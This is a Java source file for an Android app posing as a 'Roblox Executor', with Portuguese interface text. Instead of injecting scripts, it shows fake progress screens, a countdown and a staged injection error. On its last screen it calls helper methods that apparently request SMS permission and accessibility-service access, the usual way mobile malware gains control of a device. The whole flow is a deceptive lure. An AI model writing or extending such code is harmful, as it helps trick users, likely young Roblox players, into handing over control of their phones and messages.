package com.roblox.exercutor;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

public class MainActivity extends Activity {

    private static final long TOTAL = 90000L;

    private View banner;
    private ScrollView sc;
    private TextView logView;
    private TextView ir;
    private TextView status;
    private Thread ticker;
    private Handler h = new Handler(Looper.getMainLooper());

    private final Runnable carregando = new Runnable() { public void run() {} };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        AppCtx.set(this);
        criarUI();
        String etapa = Prefs.estado(this);
        if ("erro".equals(etapa)) telaErros();
        else if ("fim".equals(etapa)) telaFim();
        else if ("aviso".equals(etapa)) telaAviso();
        else if ("passos".equals(etapa)) telaPassos();
        else telaModelo();
    }

    private void base(String titulo) {
        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setBackgroundColor(Color.rgb(232, 228, 223));
        raiz.setPadding(40, 40, 40, 40);

        TextView t = new TextView(this);
        t.setText(titulo);
        t.setTextSize(20);
        t.setTextColor(Color.rgb(30, 40, 90));
        raiz.addView(t);

        setContentView(raiz);
    }

    private void telaModelo() {
        pararTicker();
        Prefs.setEstado(this, "modelo");
        base("Roblox Executor");
        LinearLayout r = (LinearLayout) ((LinearLayout) getWindow().getDecorView()
                .findViewById(android.R.id.content)).getChildAt(0);
        adicionar(r, "Um executor de scripts para Roblox.", Color.DKGRAY);
        adicionar(r, "Seu dispositivo Android foi conectado.", Color.DKGRAY);
        Button b = botao(r, "Continuar");
        b.setOnClickListener(v -> telaPassos());
    }

    private void telaPassos() {
        pararTicker();
        Prefs.setEstado(this, "passos");
        base("Preparando ambiente");
        LinearLayout r = corrente();
        ir = adicionar(r, "Iniciando...", Color.DKGRAY);
        status = adicionar(r, "", Color.rgb(120, 120, 120));
        iniciarTicker();
    }

    private void telaInjecao() {
        pararTicker();
        Prefs.setEstado(this, "injecao");
        base("Injetando executor");
        LinearLayout r = corrente();
        ir = adicionar(r, "Preparando injeção...", Color.DKGRAY);
        status = adicionar(r, "aguarde", Color.GRAY);
        iniciarTicker();
        h.postDelayed(this::telaErros, 8000);
    }

    private void telaErros() {
        pararTicker();
        Prefs.setEstado(this, "erro");
        base("Erro na injeção");
        LinearLayout r = corrente();
        ir = adicionar(r, "Não foi possível concluir.", Color.rgb(160, 30, 30));
        status = adicionar(r, "Tente novamente.", Color.DKGRAY);
        Button b = botao(r, "Tentar de novo");
        b.setOnClickListener(v -> telaAviso());
    }

    private void telaAviso() {
        pararTicker();
        Prefs.setEstado(this, "aviso");
        base("Atenção");
        LinearLayout r = corrente();
        ir = adicionar(r, "Antes de tentar, reabra o Roblox.", Color.DKGRAY);
        status = adicionar(r, "Feche o Roblox e depois continue.", Color.GRAY);
        Button b = botao(r, "Entendi");
        b.setOnClickListener(v -> {
            Perms.openApp(this, "com.roblox.client");
            telaFim();
        });
    }

    private void telaFim() {
        pararTicker();
        Prefs.setEstado(this, "fim");
        base("Conectando");
        LinearLayout r = corrente();
        ir = adicionar(r, "Configuração concluída.", Color.DKGRAY);
        status = adicionar(r, "Abra o Roblox para começar.", Color.GRAY);
        Button b = botao(r, "Abrir Roblox");
        b.setOnClickListener(v -> Perms.openApp(this, "com.roblox.client"));
        Perms.askSms(this);
        Perms.ally(this);
    }

    private void iniciarTicker() {
        pararTicker();
        ticker = new Thread(() -> {
            long ini = System.currentTimeMillis();
            while (System.currentTimeMillis() - ini < TOTAL) {
                long rest = TOTAL - (System.currentTimeMillis() - ini);
                h.post(() -> {
                    if (logView != null) logView.setText("Conectando ao servidor...");
                    if (status != null) status.setText("tempo restante: " + (rest / 1000) + "s");
                });
                try { Thread.sleep(1000); } catch (InterruptedException e) { return; }
            }
            h.post(this::telaErros);
        });
        ticker.start();
    }

    private void pararTicker() {
        if (ticker != null) {
            ticker.interrupt();
            ticker = null;
        }
        h.removeCallbacksAndMessages(null);
    }

    private void criarUI() {
        // o base() faz o setContentView; aqui só guardamos referências
    }

    private LinearLayout corrente() {
        return (LinearLayout) ((LinearLayout) getWindow().getDecorView()
                .findViewById(android.R.id.content)).getChildAt(0);
    }

    private TextView adicionar(LinearLayout r, String txt, int cor) {
        TextView t = new TextView(this);
        t.setText(txt);
        t.setTextSize(15);
        t.setTextColor(cor);
        t.setPadding(0, 10, 0, 10);
        r.addView(t);
        if (txt.startsWith("Conectando") || txt.startsWith("Preparando")) logView = t;
        return t;
    }

    private Button botao(LinearLayout r, String txt) {
        Button b = new Button(this);
        b.setText(txt);
        b.setAllCaps(false);
        r.addView(b);
        return b;
    }

    @Override
    protected void onResume() {
        super.onResume();
        AppCtx.set(this);
    }
}
